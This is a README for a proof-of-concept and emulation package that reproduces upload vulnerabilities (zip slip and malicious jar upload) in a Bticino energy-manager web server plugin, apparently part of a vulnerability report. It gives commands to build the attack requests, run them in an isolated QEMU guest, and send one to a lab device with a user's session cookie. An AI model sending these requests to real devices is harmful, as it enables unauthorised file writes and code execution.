# B15-04 PoC and emulation material

Target: `wsmeasure.jar` from `Energy_Manager_Web_Server_PM1WS10_32_255_4_0_1.zip`
(Bticino Energy Manager Web Server PM1WS10, FW 32.255.4.0.1; HSYCO 3.10.0 BETA Build 0140 + `plugins/wsmeasure` 4.0.1).

The vendor jar is never patched. `UploadHarness` only loads its classes and calls the vendor handler.

| File | Purpose |
| --- | --- |
| `../poc.py` | builds the `POST /x/raw?upload` requests (`gen zipslip`, `gen jar`, `gen zipjar`) and can send them (`send`) |
| `UploadHarness.java` | driver: feeds a raw request (`*.http`) to the vendor's `plugins.wsmeasure.user.httpRawEvent(...)` with the same arguments `RequestProcessor.httpRaw()` passes (body stream in, response bytes out) |
| `guest-init.sh` | `/init` of the disposable QEMU guest: runs the four requests and prints the effects on the serial console |
| `build_guest.sh` | builds a Debian bookworm **armhf** guest root (busybox + `openjdk-17-jre-headless`) in `<work>/guest`, packages verified against the signed InRelease |
| `fetch_jdk.sh` | fetches a host OpenJDK 17 (java/javac/javap) into `<work>/jdk` the same way (needed for `javac` and `javap`) |
| `pack_run.sh` | packs the guest into an initramfs and boots it once in `qemu-system-arm` |
| `disasm.sh`, `static_shots.sh`, `mkshot.py`, `emu_shots.sh` | regenerate `image/1-3.png` (javap listings) and `image/4-5_emulation.png` from the real logs |
| `run_console.log`, `qemu.cmd`, `run_started.txt`, `run_finished.txt` | raw evidence of the run quoted in the report (2026-12-28 12:37-12:42 UTC) |

## Reproduce (paths below are scratch; nothing is installed on the host)

```sh
RD=<report_dir>; W=$RD/_work; FW=<...>/Energy_Manager_Web_Server_PM1WS10_32_255_4_0_1.zip
mkdir -p $W/dl && python3 -I unpack.py "$FW" $W/payload                 # -> $W/payload/wsmeasure.jar + payload/app/
bash fetch_jdk.sh "$W" amd64 && J=$W/jdk/usr/lib/jvm/java-17-openjdk-amd64
mkdir -p $W/harness $W/req && $J/bin/javac -d $W/harness UploadHarness.java && (cd $W/harness && $J/bin/jar cfe harness.jar UploadHarness UploadHarness.class)
python3 -I ../poc.py gen zipslip --vendor-jar $W/payload/wsmeasure.jar -o $W/req/req1_zipslip
python3 -I ../poc.py gen jar     --vendor-jar $W/payload/wsmeasure.jar --checkpoint 14     -o $W/req/req2_jar_cp14
python3 -I ../poc.py gen jar     --vendor-jar $W/payload/wsmeasure.jar --checkpoint 999999 -o $W/req/req3_jar_cp999999
python3 -I ../poc.py gen zipjar  --vendor-jar $W/payload/wsmeasure.jar --checkpoint 14     -o $W/req/req4_zipjar_cp14
bash disasm.sh "$J" $W/payload/app $W/asm                                  # javap listings
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH                           # cpio
bash build_guest.sh "$W" && bash pack_run.sh "$W" "$RD" run                 # one QEMU VM, serial log in $W/emu/run/console.log
```

`pack_run.sh` uses `~/datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp` and
`qemu-system-arm -M virt -cpu cortex-a15 -m 1536 -smp 2 -accel tcg ... -nic none`.
The guest has no network. `user.dir` is `/opt/wsmeasure`, the JVM runs as uid 0 (the device
process is assumed to run as root: the user code executes `/etc/init.d/ssh stop|start` and `killall sshd`).

Against a lab device instead of the emulator:

```sh
python3 -I ../poc.py gen zipslip --vendor-jar wsmeasure.jar -o /tmp/req1
python3 -I ../poc.py send https://<device>/ --cookie "key=<session key of any PIN user>" --body /tmp/req1.body
```
